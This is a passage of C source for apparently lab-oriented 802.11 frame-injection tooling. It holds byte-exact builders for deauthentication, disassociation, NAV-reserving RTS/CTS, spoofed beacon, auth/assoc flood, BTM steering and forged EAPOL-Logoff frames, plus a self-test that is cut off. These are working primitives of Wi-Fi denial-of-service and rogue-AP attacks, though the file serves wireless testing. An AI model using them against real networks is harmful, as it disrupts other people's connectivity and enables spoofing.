// Frame-level TX lab tooling: per-frame overrides, teardown, NAV, beacon,
// auth/assoc stress, 802.11v BTM steering and EAPOL-Logoff generators.
// Pure section included near the top of t2u.c; radio/CLI section included
// after injectRadio/mon_tx helpers are declared.
#if !defined(T2U_LAB_RADIO) && !defined(T2U_LAB_H)
#define T2U_LAB_H

#include <errno.h>
#include <fcntl.h>
#include <stdbool.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>

#define LAB_MAX_FRAME 4056
#define LAB_MAX_CANDIDATES 64
#define LAB_MAX_SSIDS 256
// 32-byte SSID plus CRLF/newline slack; rejects oversized list files before reading.
#define LAB_SSID_LIST_MAX_BYTES (LAB_MAX_SSIDS * 64)

static void labPutLe16(uint8_t *p, uint16_t v) {
  p[0] = (uint8_t)(v & 0xff); p[1] = (uint8_t)(v >> 8);
}

static uint16_t labGetLe16(const uint8_t *p) {
  return (uint16_t)(p[0] | ((uint16_t)p[1] << 8));
}

static void labPutLe32(uint8_t *p, uint32_t v) {
  p[0] = (uint8_t)v; p[1] = (uint8_t)(v >> 8);
  p[2] = (uint8_t)(v >> 16); p[3] = (uint8_t)(v >> 24);
}

static bool labParseMac(const char *s, uint8_t mac[6]) {
  static const char hex[] = "0123456789abcdefABCDEF";
  if (!s || strlen(s) != 17) return false;
  for (unsigned i = 0; i < 6; i++) {
    if (strchr(hex, s[i * 3]) == NULL || strchr(hex, s[i * 3 + 1]) == NULL) return false;
    unsigned hi = s[i * 3] <= '9' ? (unsigned)(s[i * 3] - '0') :
      (s[i * 3] <= 'F' ? (unsigned)(s[i * 3] - 'A' + 10) : (unsigned)(s[i * 3] - 'a' + 10));
    unsigned lo = s[i * 3 + 1] <= '9' ? (unsigned)(s[i * 3 + 1] - '0') :
      (s[i * 3 + 1] <= 'F' ? (unsigned)(s[i * 3 + 1] - 'A' + 10) : (unsigned)(s[i * 3 + 1] - 'a' + 10));
    mac[i] = (uint8_t)((hi << 4) | lo);
    if (i < 5 && s[i * 3 + 2] != ':') return false;
  }
  return true;
}

static bool labParseUint(const char *s, unsigned long max, unsigned long *out) {
  if (!s || !*s || !out) return false;
  unsigned long v = 0;
  for (const char *p = s; *p; p++) {
    if (*p < '0' || *p > '9') return false;
    unsigned digit = (unsigned)(*p - '0');
    if (digit > max || v > (max - digit) / 10) return false;
    v = v * 10 + digit;
  }
  *out = v;
  return true;
}

static bool labMacZero(const uint8_t mac[6]) {
  return memcmp(mac, "\0\0\0\0\0\0", 6) == 0;
}

struct LabFrameOverrides {
  bool hasTa, hasRa, hasBssid, hasAddr4, hasSeq, hasFrag, hasDuration, seqFixed;
  uint8_t ta[6], ra[6], bssid[6], addr4[6];
  unsigned seq, frag, duration;
};

// Apply frame overrides within the actual MPDU length/type boundaries:
// duration at 2; RA/Addr1 at 4; TA/Addr2 at 10 on mgmt/data and control frames
// that carry Addr2 (BAR 0x8*, BA 0x9*, PS-Poll 0xa*, RTS 0xb*, CF-End 0xe*,
// CF-End+Ack 0xf*) when len >= 16; BSSID/Addr3 at 16
// and SeqCtrl at 22 on mgmt/data (len >= 22 / >= 24); Addr4 at 24 only on
// ToDS+FromDS data frames (>= 30B).
static bool labApplyOverrides(uint8_t *frame, size_t len, const struct LabFrameOverrides *o) {
  if (!frame || !o || len < 10) return false;
  unsigned type = frame[0] & 0x0c; // 0x00 mgmt, 0x04 control, 0x08 data
  unsigned subtype = frame[0] >> 4;
  bool control = type == 0x04;
  bool hasAddr2 = !control || subtype == 0x08 || subtype == 0x09 ||
                  subtype == 0x0a || subtype == 0x0b ||
                  subtype == 0x0e || subtype == 0x0f;
  if (o->hasDuration && len >= 4) labPutLe16(frame + 2, (uint16_t)(o->duration & 0xffffu));
  if (o->hasRa && len >= 10) memcpy(frame + 4, o->ra, 6);
  if (o->hasTa && hasAddr2 && len >= 16) memcpy(frame + 10, o->ta, 6);
  if (o->hasBssid && !control && len >= 22) memcpy(frame + 16, o->bssid, 6);
  if ((o->hasSeq || o->hasFrag) && !control && len >= 24) {
    uint16_t sc = labGetLe16(frame + 22);
    if (o->hasSeq) sc = (uint16_t)((sc & 0x000fu) | ((o->seq & 0xfffu) << 4));
    if (o->hasFrag) sc = (uint16_t)((sc & 0xfff0u) | (o->frag & 0x0fu));
    labPutLe16(frame + 22, sc);
  }
  if (o->hasAddr4 && type == 0x08 && (frame[1] & 3) == 3 && len >= 30)
    memcpy(frame + 24, o->addr4, 6);
  return true;
}

static size_t labHeader(uint8_t *out, uint16_t fc, uint16_t duration,
                        const uint8_t a1[6], const uint8_t a2[6], const uint8_t a3[6],
                        unsigned seq, unsigned frag) {
  memset(out, 0, 24);
  labPutLe16(out, fc);
  labPutLe16(out + 2, duration);
  if (a1) memcpy(out + 4, a1, 6);
  if (a2) memcpy(out + 10, a2, 6);
  if (a3) memcpy(out + 16, a3, 6);
  labPutLe16(out + 22, (uint16_t)(((seq & 0xfffu) << 4) | (frag & 0x0fu)));
  return 24;
}

static size_t labAppendRatesIe(uint8_t *out) {
  static const uint8_t rates[10] = {0x01, 0x08, 0x82, 0x84, 0x8b, 0x96, 0x0c, 0x12, 0x18, 0x24};
  memcpy(out, rates, sizeof(rates));
  return sizeof(rates);
}

static size_t labAppendRsnIe(uint8_t *out) {
  // WPA2-PSK (00:0f:ac:02) with CCMP-128 (00:0f:ac:04) group/pairwise, v1, caps 0.
  static const uint8_t rsn[24] = {
    0x30, 0x16, 0x01, 0x00, 0x00, 0x0f, 0xac, 0x04,
    0x01, 0x00, 0x00, 0x0f, 0xac, 0x04, 0x01, 0x00,
    0x00, 0x0f, 0xac, 0x02, 0x00, 0x00
  };
  memcpy(out, rsn, sizeof(rsn));
  return sizeof(rsn);
}

// Deauthentication (0x00c0) or Disassociation (0x00a0), 26 bytes.
static size_t labBuildDeauth(uint8_t *out, size_t cap, bool disassoc,
                             const uint8_t target[6], const uint8_t src[6],
                             const uint8_t bssid[6], uint16_t duration,
                             uint16_t reason, unsigned seq, unsigned frag) {
  if (!out || cap < 26 || !target || !src || !bssid) return 0;
  labHeader(out, disassoc ? 0x00a0 : 0x00c0, duration, target, src, bssid, seq, frag);
  labPutLe16(out + 24, reason);
  return 26;
}

enum LabNavType { LAB_NAV_RTS = 0, LAB_NAV_CTS = 1, LAB_NAV_CTS2SELF = 2 };

static size_t labBuildNav(uint8_t *out, size_t cap, enum LabNavType type,
                          const uint8_t ra[6], const uint8_t ta[6], uint16_t durationUs) {
  if (!out || !ra) return 0;
  if (type == LAB_NAV_RTS) {
    if (cap < 16 || !ta) return 0;
    memset(out, 0, 16);
    labPutLe16(out, 0x00b4);
    labPutLe16(out + 2, durationUs);
    memcpy(out + 4, ra, 6);
    memcpy(out + 10, ta, 6);
    return 16;
  }
  if (type != LAB_NAV_CTS && type != LAB_NAV_CTS2SELF) return 0;
  if (cap < 10) return 0;
  memset(out, 0, 10);
  labPutLe16(out, 0x00c4);
  labPutLe16(out + 2, durationUs);
  memcpy(out + 4, ra, 6);
  return 10;
}

struct LabBeaconParams {
  bool probeResp, hidden, privacy, rsn, channelIe;
  const char *ssid;
  size_t ssidLen; // 0..32 (ignored when hidden)
  uint8_t bssid[6];
  const uint8_t *da; // NULL -> broadcast
  unsigned channel, seq, frag;
  uint16_t duration, beaconInt;
};

static size_t labBuildBeacon(uint8_t *out, size_t cap, const struct LabBeaconParams *p) {
  if (!out || !p || p->channel < 1 || p->channel > 165) return 0;
  size_t ssidLen = p->hidden ? 0 : p->ssidLen;
  if (ssidLen > 32 || (ssidLen && !p->ssid)) return 0;
  size_t need = 36 + (2 + ssidLen) + 10 + (p->channelIe ? 3 : 0) +
    (p->probeResp ? 0 : 6) + (p->rsn ? 24 : 0);
  if (cap < need) return 0;
  static const uint8_t broadcast[6] = {0xff,0xff,0xff,0xff,0xff,0xff};
  labHeader(out, p->probeResp ? 0x0050 : 0x0080, p->duration,
            p->da ? p->da : broadcast, p->bssid, p->bssid, p->seq, p->frag);
  memset(out + 24, 0, 8); // Timestamp (0)
  labPutLe16(out + 32, p->beaconInt ? p->beaconInt : 100);
  uint16_t capInfo = (uint16_t)(0x0021 | ((p->privacy || p->rsn) ? 0x0010 : 0));
  labPutLe16(out + 34, capInfo);
  uint8_t *ie = out + 36;
  *ie++ = 0x00; *ie++ = (uint8_t)ssidLen;
  if (ssidLen) { memcpy(ie, p->ssid, ssidLen); ie += ssidLen; }
  ie += labAppendRatesIe(ie);
  if (p->channelIe) { *ie++ = 0x03; *ie++ = 0x01; *ie++ = (uint8_t)p->channel; }
  if (!p->probeResp) {
    // TIM: DTIM count 0, DTIM period 1, bitmap control 0, bitmap 0x00.
    *ie++ = 0x05; *ie++ = 0x04; *ie++ = 0x00; *ie++ = 0x01; *ie++ = 0x00; *ie++ = 0x00;
  }
  if (p->rsn) ie += labAppendRsnIe(ie);
  return (size_t)(ie - out);
}

// Open System Authentication request: 30 bytes, alg 0, transaction seq 1, status 0.
static size_t labBuildAuth(uint8_t *out, size_t cap, const uint8_t bssid[6],
                           const uint8_t src[6], uint16_t duration,
                           unsigned seq, unsigned frag) {
  if (!out || cap < 30 || !bssid || !src) return 0;
  labHeader(out, 0x00b0, duration, bssid, src, bssid, seq, frag);
  labPutLe16(out + 24, 0);
  labPutLe16(out + 26, 1);
  labPutLe16(out + 28, 0);
  return 30;
}

// Association Request: capability, listen interval, SSID IE, Supported Rates IE.
static size_t labBuildAssocReq(uint8_t *out, size_t cap, const uint8_t bssid[6],
                               const uint8_t src[6], const char *ssid, size_t ssidLen,
                               uint16_t duration, uint16_t capability, uint16_t listenInt,
                               unsigned seq, unsigned frag) {
  if (!out || cap < 72 || !bssid || !src || ssidLen > 32 || (ssidLen && !ssid)) return 0;
  labHeader(out, 0x0000, duration, bssid, src, bssid, seq, frag);
  labPutLe16(out + 24, capability);
  labPutLe16(out + 26, listenInt);
  uint8_t *ie = out + 28;
  *ie++ = 0x00; *ie++ = (uint8_t)ssidLen;
  if (ssidLen) { memcpy(ie, ssid, ssidLen); ie += ssidLen; }
  ie += labAppendRatesIe(ie);
  return (size_t)(ie - out);
}

struct LabCandidate { uint8_t bssid[6]; unsigned channel, phy, opClass; };

// Default IEEE 802.11 operating class for a channel; 0 when no class maps it.
static unsigned labBtmOpClassForChannel(unsigned channel) {
  if (channel >= 1 && channel <= 13) return 81;
  if (channel == 14) return 82;
  if (channel >= 36 && channel <= 48) return 115;
  if (channel >= 52 && channel <= 64) return 118;
  if (channel >= 100 && channel <= 144) return 121;
  if (channel >= 149 && channel <= 161) return 124;
  if (channel == 165) return 125;
  return 0;
}

// Parse SSID list text into bounded lines: one SSID per non-empty line, <=32
// bytes, at most LAB_MAX_SSIDS entries. Embedded NUL and overlong lines fail.
static bool labParseSsidList(char out[LAB_MAX_SSIDS][33], unsigned *outCount,
                             const char *data, size_t length) {
  if (!out || !outCount || !data || !length || length > LAB_SSID_LIST_MAX_BYTES)
    return false;
  unsigned count = 0;
  size_t pos = 0;
  while (pos < length) {
    size_t end = pos;
    while (end < length && data[end] != '\n') end++;
    size_t lineLen = end - pos;
    while (lineLen && data[pos + lineLen - 1] == '\r') lineLen--;
    if (memchr(data + pos, '\0', lineLen)) return false;
    if (lineLen) {
      if (lineLen > 32 || count >= LAB_MAX_SSIDS) return false;
      memcpy(out[count], data + pos, lineLen);
      out[count][lineLen] = 0;
      count++;
    }
    pos = end < length ? end + 1 : length;
  }
  if (!count) return false;
  *outCount = count;
  return true;
}

// One injected frame result: only a whole exchange success counts as sent and
// an acknowledged token exchange as acked. A bulk-OUT token timeout means the
// frame left the adapter without a firmware ACK report; count it separately
// and keep the loop alive unless interrupted.
struct LabTxCounters { unsigned sent, acked, noAck; };
static bool labAccountExchange(int rc, bool token, bool wasInterrupted,
                               struct LabTxCounters *counters, int *result) {
  if (!counters || !result) return false;
  if (rc == 0) {
    counters->sent++;
    if (token) counters->acked++;
    return true;
  }
  if (token && rc == LIBUSB_ERROR_TIMEOUT && !wasInterrupted) {
    counters->noAck++;
    return true;
  }
  if (rc == LIBUSB_ERROR_INTERRUPTED || wasInterrupted) return false;
  *result = rc;
  return false;
}

struct LabBtmParams {
  uint8_t clientMac[6], apBssid[6];
  uint8_t dialogToken;
  bool disassocImminent;
  uint16_t disassocTimer, duration;
  uint8_t validInterval;
  unsigned seq, frag;
  const struct LabCandidate *candidates;
  unsigned candidateCount;
};

// Parse BSSID,CHANNEL[,PHY[,OPCLASS]] candidate spec. PHY defaults to 0x00;
// OPCLASS 0/omitted derives from the channel, a nonzero value is preserved.
static bool labParseCandidate(const char *spec, struct LabCandidate *cand) {
  if (!spec || !cand) return false;
  const char *c1 = strchr(spec, ',');
  if (!c1) return false;
  const char *c2 = strchr(c1 + 1, ',');
  const char *c3 = c2 ? strchr(c2 + 1, ',') : NULL;
  if (c3 && strchr(c3 + 1, ',')) return false;
  char macBuf[18];
  size_t macLen = (size_t)(c1 - spec);
  if (macLen != 17) return false;
  memcpy(macBuf, spec, macLen); macBuf[macLen] = 0;
  if (!labParseMac(macBuf, cand->bssid) || (cand->bssid[0] & 1) || labMacZero(cand->bssid))
    return false;
  unsigned long ch = 0, phy = 0, opClass = 0;
  const char *chStart = c1 + 1;
  const char *chEnd = c2 ? c2 : NULL;
  size_t chLen = chEnd ? (size_t)(chEnd - chStart) : strlen(chStart);
  if (chLen == 0 || chLen >= 8) return false;
  char chBuf[8];
  memcpy(chBuf, chStart, chLen); chBuf[chLen] = 0;
  if (!labParseUint(chBuf, 165, &ch)) return false;
  if (c2) {
    const char *phyStart = c2 + 1;
    const char *phyEnd = c3 ? c3 : spec + strlen(spec);
    size_t phyLen = (size_t)(phyEnd - phyStart);
    if (phyLen == 0 || phyLen >= 8) return false;
    char phyBuf[8];
    memcpy(phyBuf, phyStart, phyLen); phyBuf[phyLen] = 0;
    if (!labParseUint(phyBuf, 255, &phy)) return false;
  }
  if (c3) {
    if (!labParseUint(c3 + 1, 255, &opClass) || opClass == 0) return false;
  }
  if (ch < 1 || ch > 165) return false;
  if (!opClass && !labBtmOpClassForChannel((unsigned)ch)) return false;
  cand->channel = (unsigned)ch;
  cand->phy = (unsigned)phy;
  cand->opClass = (unsigned)opClass;
  return true;
}

static size_t labBuildBtmReq(uint8_t *out, size_t cap, const struct LabBtmParams *p) {
  if (!out || !p || p->candidateCount > LAB_MAX_CANDIDATES ||
      (p->candidateCount && !p->candidates)) return 0;
  size_t need = 31 + (size_t)p->candidateCount * 15;
  if (cap < need) return 0;
  labHeader(out, 0x00d0, p->duration, p->clientMac, p->apBssid, p->apBssid, p->seq, p->frag);
  out[24] = 10; // Category: WNM (802.11v)
  out[25] = 7;  // Action: BSS Transition Management Request
  out[26] = p->dialogToken;
  out[27] = (uint8_t)((p->candidateCount ? 0x01u : 0u) | (p->disassocImminent ? 0x04u : 0u));
  labPutLe16(out + 28, p->disassocTimer);
  out[30] = p->validInterval;
  uint8_t *pos = out + 31;
  for (unsigned i = 0; i < p->candidateCount; i++) {
    const struct LabCandidate *c = &p->candidates[i];
    *pos++ = 52;   // Neighbor Report element (WLAN_EID_NEIGHBOR_REPORT)
    *pos++ = 13;   // BSSID(6) + BSSID Info(4) + OpClass(1) + Channel(1) + PHY(1)
    memcpy(pos, c->bssid, 6); pos += 6;
    labPutLe32(pos, 0x03u); pos += 4; // BSSID info: AP reachable
    unsigned opClass = c->opClass ? c->opClass : labBtmOpClassForChannel(c->channel);
    if (!opClass || c->channel > 255) return 0;
    *pos++ = (uint8_t)opClass;
    *pos++ = (uint8_t)c->channel;
    *pos++ = (uint8_t)c->phy;
  }
  return (size_t)(pos - out);
}

// 802.11 Data ToDS=1 carrying EAPOL-Logoff: 24 + 8 (LLC/SNAP) + 4 (EAPOL) = 36 bytes.
static size_t labBuildEapolLogoff(uint8_t *out, size_t cap, const uint8_t apBssid[6],
                                  const uint8_t clientMac[6], const uint8_t src[6],
                                  uint8_t eapolVersion, uint16_t duration,
                                  unsigned seq, unsigned frag) {
  if (!out || cap < 36 || !apBssid || !clientMac) return 0;
  labHeader(out, 0x0108, duration, apBssid, src ? src : clientMac, apBssid, seq, frag);
  static const uint8_t llc[8] = {0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8e};
  memcpy(out + 24, llc, 8);
  out[32] = eapolVersion;
  out[33] = 0x02; // EAPOL-Logoff
  out[34] = 0x00; out[35] = 0x00; // Length 0 (BE)
  return 36;
}

static int labSelftest(void) {
  static const uint8_t macA[6] = {0x02,0x11,0x22,0x33,0x44,0x55};
  static const uint8_t macB[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0xee};
  static const uint8_t macC[6] = {0x02,0xde,0xad,0xbe,0xef,0x01};
  uint8_t buf[1024];

  // 1. Per-frame overrides across mgmt, RTS, CTS/ACK, data and 4-addr data.
  struct LabFrameOverrides o;
  memset(&o, 0, sizeof(o));
  o.hasTa = o.hasRa = o.hasBssid = o.hasAddr4 = o.hasSeq = o.hasFrag = o.hasDuration = true;
  memcpy(o.ra, macA, 6); memcpy(o.ta, macB, 6); memcpy(o.bssid, macC, 6);
  static const uint8_t mac4[6] = {0x02,1,2,3,4,5};
  memcpy(o.addr4, mac4, 6);
  o.seq = 4095; o.frag = 15; o.duration = 0x1234;
  memset(buf, 0xaa, sizeof(buf));
  buf[0] = 0x08; buf[1] = 0x03; // 4-address data frame (ToDS+FromDS)
  labPutLe16(buf + 22, 0x0000);
  if (!labApplyOverrides(buf, 30, &o)) return 1;
  if (labGetLe16(buf + 2) != 0x1234 || memcmp(buf + 4, macA, 6) ||
      memcmp(buf + 10, macB, 6) || memcmp(buf + 16, macC, 6) ||
      memcmp(buf + 24, mac4, 6) || labGetLe16(buf + 22) != ((4095u << 4) | 15u)) return 1;
  for (size_t i = 30; i < sizeof(buf); i++) if (buf[i] != 0xaa) return 1;

  // 1-address data buffer of 28 bytes: Addr4 (24..29) must never be partially written.
  memset(buf, 0xaa, sizeof(buf)); buf[0] = 0x08; buf[1] = 0x00;
  if (!labApplyOverrides(buf, 28, &o)) return 1;
  for (size_t i = 24; i < sizeof(buf); i++) if (buf[i] != 0xaa) return 1;
  if (labGetLe16(buf + 22) != ((4095u << 4) | 15u) || memcmp(buf + 16, macC, 6)) return 1;

  // 2-address data with ToDS=1 only: Addr4 must not apply.
  memset(buf, 0xaa, sizeof(buf)); buf[0] = 0x08; buf[1] = 0x01;
  if (!labApplyOverrides(buf, 36, &o)) return 1;
  for (size_t i = 24; i < 30; i++) if (buf[i] != 0xaa) return 1;

  // RTS (16B): duration, addr1, addr2 only.
  memset(buf, 0xaa, sizeof(buf)); buf[0] = 0xb4; buf[1] = 0x00;
  if (!labApplyOverrides(buf, 16, &o)) return 1;
  if (labGetLe16(buf + 2) != 0x1234 || memcmp(buf + 4, macA, 6) || memcmp(buf + 10, macB, 6)) return 1;
  for (size_t i = 16; i < sizeof(buf); i++) if (buf[i] != 0xaa) return 1;
  // BAR (0x84), BA (0x94), CF-End (0xe4), CF-End+Ack (0xf4) also carry Addr2.
  static const uint8_t ctrlA2[] = {0x84, 0x94, 0xe4, 0xf4};
  for (unsigned i = 0; i < sizeof(ctrlA2); i++) {
    memset(buf, 0xaa, sizeof(buf)); buf[0] = ctrlA2[i]; buf[1] = 0x00;
    if (!labApplyOverrides(buf, 16, &o)) return 1;
    if (memcmp(buf + 4, macA, 6) || memcmp(buf + 10, macB, 6)) return 1;
  }

  // CTS/ACK (10B control): duration, addr1 only even when buffer is larger.
  memset(buf, 0xaa, sizeof(buf)); buf[0] = 0xc4; buf[1] = 0x00;
  if (!labApplyOverrides(buf, 32, &o)) return 1;
  if (labGetLe16(buf + 2) != 0x1234 || memcmp(buf + 4, macA, 6)) return 1;
  for (size_t i = 10; i < sizeof(buf); i++) if (buf[i] != 0xaa) return 1;
  memset(buf, 0xaa, sizeof(buf)); buf[0] = 0xd4;
  if (!labApplyOverrides(buf, 10, &o)) return 1;
  for (size_t i = 10; i < sizeof(buf); i++) if (buf[i] != 0xaa) return 1;

  // Partial SeqCtrl updates preserve the other field; tiny frames never write out of range.
  memset(buf, 0, sizeof(buf)); buf[0] = 0x08; labPutLe16(buf + 22, 0x0123); // seq 0x12, frag 3
  memset(&o, 0, sizeof(o)); o.hasFrag = true; o.frag = 7;
  if (!labApplyOverrides(buf, 24, &o) || labGetLe16(buf + 22) != ((0x12u << 4) | 7u)) return 1;
  memset(&o, 0, sizeof(o)); o.hasSeq = true; o.seq = 4095;
  if (!labApplyOverrides(buf, 24, &o) || labGetLe16(buf + 22) != ((4095u << 4) | 7u)) return 1;
  memset(buf, 0xaa, sizeof(buf)); buf[0] = 0x08;
  if (labApplyOverrides(buf, 9, &o) || labApplyOverrides(NULL, 30, &o) || labApplyOverrides(buf, 24, NULL)) return 1;
  if (buf[2] != 0xaa || buf[22] != 0xaa) return 1;
  if ((4095u + 1u) % 4096u != 0) return 1;

  // MAC and unsigned parsers.
  uint8_t parsedMac[6];
  if (!labParseMac("02:11:22:33:44:55", parsedMac) || memcmp(parsedMac, macA, 6) ||
      labParseMac("2:11:22:33:44:55", parsedMac) || labParseMac("02:11:22:33:44:gg", parsedMac)) return 1;
  unsigned long uval = 0;
  if (!labParseUint("4095", 4095, &uval) || uval != 4095 ||
      labParseUint("4096", 4095, &uval) || labParseUint("-1", 4095, &uval) ||
      labParseUint(" 1", 4095, &uval) || labParseUint("1x", 4095, &uval) ||
      labParseUint("", 4095, &uval) || labParseUint("184467440737095516160", 4095, &uval)) return 1;

  // 2. Deauth / disassoc exact bytes.
  size_t n = labBuildDeauth(buf, sizeof(buf), false, macB, macA, macC, 0x013a, 7, 42, 2);
  if (n != 26 || buf[0] != 0xc0 || buf[1] != 0x00 || labGetLe16(buf + 2) != 0x013a ||
      memcmp(buf + 4, macB, 6) || memcmp(buf + 10, macA, 6) || memcmp(buf + 16, macC, 6) ||
      labGetLe16(buf + 22) != ((42u << 4) | 2u) || labGetLe16(buf + 24) != 7) return 1;
  if (labBuildDeauth(buf, sizeof(buf), true, macB, macA, macC, 0, 3, 0, 0) != 26 ||
      buf[0] != 0xa0 || labGetLe16(buf + 24) != 3) return 1;
  if (labBuildDeauth(buf, 25, false, macB, macA, macC, 0, 3, 0, 0) != 0) return 1;

  // 3. NAV frames: RTS 16B, CTS 10B, CTS-to-self RA=TA.
  if (labBuildNav(buf, sizeof(buf), LAB_NAV_RTS, macB, macA, 1000) != 16 ||
      labGetLe16(buf) != 0x00b4 || labGetLe16(buf + 2) != 1000 ||
      memcmp(buf + 4, macB, 6) || memcmp(buf + 10, macA, 6)) return 1;
  if (labBuildNav(buf, sizeof(buf), LAB_NAV_CTS, macB, NULL, 500) != 10 ||
      labGetLe16(buf) != 0x00c4 || labGetLe16(buf + 2) != 500 || memcmp(buf + 4, macB, 6)) return 1;
  if (labBuildNav(buf, sizeof(buf), LAB_NAV_CTS2SELF, macA, macA, 200) != 10 ||
      labGetLe16(buf) != 0x00c4 || memcmp(buf + 4, macA, 6)) return 1;

  // 4. Beacon / Probe Response IEs and flags.
  struct LabBeaconParams bp;
  memset(&bp, 0, sizeof(bp));
  bp.ssid = "LabNet"; bp.ssidLen = 6; bp.channel = 6; memcpy(bp.bssid, macC, 6);
  bp.seq = 17; bp.frag = 1; bp.channelIe = true;
  n = labBuildBeacon(buf, sizeof(buf), &bp);
  if (n != 36 + 8 + 10 + 3 + 6 || buf[0] != 0x80 || buf[1] != 0x00 ||
      labGetLe16(buf + 22) != ((17u << 4) | 1u) || labGetLe16(buf + 32) != 100 ||
      labGetLe16(buf + 34) != 0x0021) return 1;
  // Walk IEs: SSID, Rates, DS, TIM.
  {
    size_t pos = 36;
    if (buf[pos] != 0 || buf[pos + 1] != 6 || memcmp(buf + pos + 2, "LabNet", 6)) return 1;
    pos += 8;
    if (buf[pos] != 1 || buf[pos + 1] != 8 || buf[pos + 2] != 0x82 || buf[pos + 9] != 0x24) return 1;
    pos += 10;
    if (buf[pos] != 3 || buf[pos + 1] != 1 || buf[pos + 2] != 6) return 1;
    pos += 3;
    if (buf[pos] != 5 || buf[pos + 1] != 4 || buf[pos + 2] != 0 || buf[pos + 3] != 1 ||
        buf[pos + 4] != 0 || buf[pos + 5] != 0) return 1;
    pos += 6;
    if (pos != n) return 1;
  }
  bp.hidden = true; bp.privacy = true; bp.rsn = true;
  size_t nH = labBuildBeacon(buf, sizeof(buf), &bp);
  if (labGetLe16(buf + 34) != 0x0031 || buf[36] != 0 || buf[37] != 0 || nH != 36 + 2 + 10 + 3 + 6 + 24) return 1;
  // Probe response: FC 0x0050, no TIM IE, still has SSID/Rates/DS/RSN.
  bp.probeResp = true; bp.hidden = false; bp.privacy = false; bp.rsn = true;
  size_t nPr = labBuildBeacon(buf, sizeof(buf), &bp);
  if (buf[0] != 0x50 || buf[1] != 0x00 || nPr != 36 + 8 + 10 + 3 + 24) return 1;
  {
    size_t pos = 36;
    pos += 2 + buf[pos + 1];
    pos += 2 + buf[pos + 1];
    if (buf[pos] != 3) return 1; // DS IE immediately follows rates; TIM absent.
    pos += 3;
    if (buf[pos] != 0x30 || buf[pos + 1] != 0x16 || pos + 24 != nPr) return 1;
  }
  // Sweep pattern check concept: 32 printable ASCII chars cover lengths 1..32.

  // 5. Auth (30B) and Assoc Request builders.
  n = labBuildAuth(buf, sizeof(buf), macC, macA, 0, 77, 0);
  if (n != 30 || buf[0] != 0xb0 || buf[1] != 0 || memcmp(buf + 4, macC, 6) ||
      memcmp(buf + 10, macA, 6) || memcmp(buf + 16, macC, 6) ||
      labGetLe16(buf + 22) != (77u << 4) || labGetLe16(buf + 24) != 0 ||
      labGetLe16(buf + 26) != 1 || labGetLe16(buf + 28) != 0) return 1;
  n = labBuildAssocReq(buf, sizeof(buf), macC, macA, "stress", 6, 0, 0x0431, 10, 78, 0);
  if (n != 28 + 8 + 10 || buf[0] != 0x00 || labGetLe16(buf + 24) != 0x0431 ||
      labGetLe16(buf + 26) != 10 || buf[28] != 0 || buf[29] != 6 ||
      memcmp(buf + 30, "stress", 6) || buf[36] != 1 || buf[37] != 8) return 1;

  // 6. BTM Request exact bytes with 0, 1 and 2 candidates and flags.
  struct LabCandidate cands[2];
  memset(cands, 0, sizeof(cands));
  memcpy(cands[0].bssid, macC, 6); cands[0].channel = 36; cands[0].phy = 0;
  memcpy(cands[1].bssid, macA, 6); cands[1].channel = 6; cands[1].phy = 0;
  struct LabBtmParams bt;
  memset(&bt, 0, sizeof(bt));
  memcpy(bt.clientMac, macA, 6); memcpy(bt.apBssid, macC, 6);
  bt.dialogToken = 0x2a; bt.disassocTimer = 100; bt.validInterval = 255;
  bt.candidates = cands; bt.candidateCount = 1; bt.seq = 9;
  n = labBuildBtmReq(buf, sizeof(buf), &bt);
  if (n != 31 + 15 || labGetLe16(buf) != 0x00d0 || (buf[1] & 3) != 0 ||
      memcmp(buf + 4, macA, 6) || memcmp(buf + 10, macC, 6) || memcmp(buf + 16, macC, 6) ||
      buf[24] != 10 || buf[25] != 7 || buf[26] != 0x2a || buf[27] != 0x01 ||
      labGetLe16(buf + 28) != 100 || buf[30] != 255) return 1;
  if (buf[31] != 52 || buf[32] != 13 || memcmp(buf + 33, macC, 6) ||
      labGetLe16(buf + 39) != 3 || buf[41] != 0 || buf[42] != 0 ||
      buf[43] != 115 || buf[44] != 36 || buf[45] != 0) return 1;
  bt.candidateCount = 0; bt.disassocImminent = true;
  n = labBuildBtmReq(buf, sizeof(buf), &bt);
  if (n != 31 || buf[27] != 0x04) return 1;
  bt.candidateCount = 2;
  if (labBuildBtmReq(buf, sizeof(buf), &bt) != 31 + 30) return 1;
  if (!labParseCandidate("02:11:22:33:44:55,36,9", &cands[0]) ||
      cands[0].channel != 36 || cands[0].phy != 9 || cands[0].opClass != 0 ||
      !labParseCandidate("02:11:22:33:44:55,6", &cands[0]) ||
      cands[0].phy != 0 || cands[0].opClass != 0 ||
      !labParseCandidate("02:11:22:33:44:55,36,0,121", &cands[0]) ||
      cands[0].opClass != 121 || cands[0].phy != 0 ||
      labParseCandidate("bad,6", &cands[0]) || labParseCandidate("02:11:22:33:44:55,0", &cands[0]) ||
      labParseCandidate("02:11:22:33:44:55,256", &cands[0]) ||
      labParseCandidate("02:11:22:33:44:55,6,", &cands[0]) ||
      labParseCandidate("02:11:22:33:44:55,6,9,", &cands[0]) ||
      labParseCandidate("02:11:22:33:44:55,6,9,0", &cands[0]) ||
      labParseCandidate("02:11:22:33:44:55,6,9,121,1", &cands[0]) ||
      labParseCandidate("02:11:22:33:44:55,49", &cands[0])) return 1;
  // Operating class mapping across every supported band and explicit override.
  static const struct { unsigned ch, opClass; } classCases[] = {
    {1, 81}, {6, 81}, {13, 81}, {14, 82}, {36, 115}, {48, 115},
    {52, 118}, {64, 118}, {100, 121}, {144, 121}, {149, 124}, {161, 124},
    {165, 125}, {49, 0}, {96, 0}, {166, 0}
  };
  for (unsigned i = 0; i < sizeof(classCases) / sizeof(classCases[0]); i++)
    if (labBtmOpClassForChannel(classCases[i].ch) != classCases[i].opClass) return 1;
  static const unsigned mappedChannels[] = {1, 14, 36, 52, 100, 144, 149, 161, 165};
  bt.candidateCount = 1;
  for (unsigned i = 0; i < sizeof(mappedChannels) / sizeof(mappedChannels[0]); i++) {
    cands[0].channel = mappedChannels[i]; cands[0].phy = 0; cands[0].opClass = 0;
    n = labBuildBtmReq(buf, sizeof(buf), &bt);
    if (n != 31 + 15 || buf[43] != (uint8_t)labBtmOpClassForChannel(mappedChannels[i]) ||
        buf[44] != (uint8_t)mappedChannels[i] || buf[45] != 0) return 1;
  }
  cands[0].channel = 36; cands[0].phy = 9; cands[0].opClass = 121;
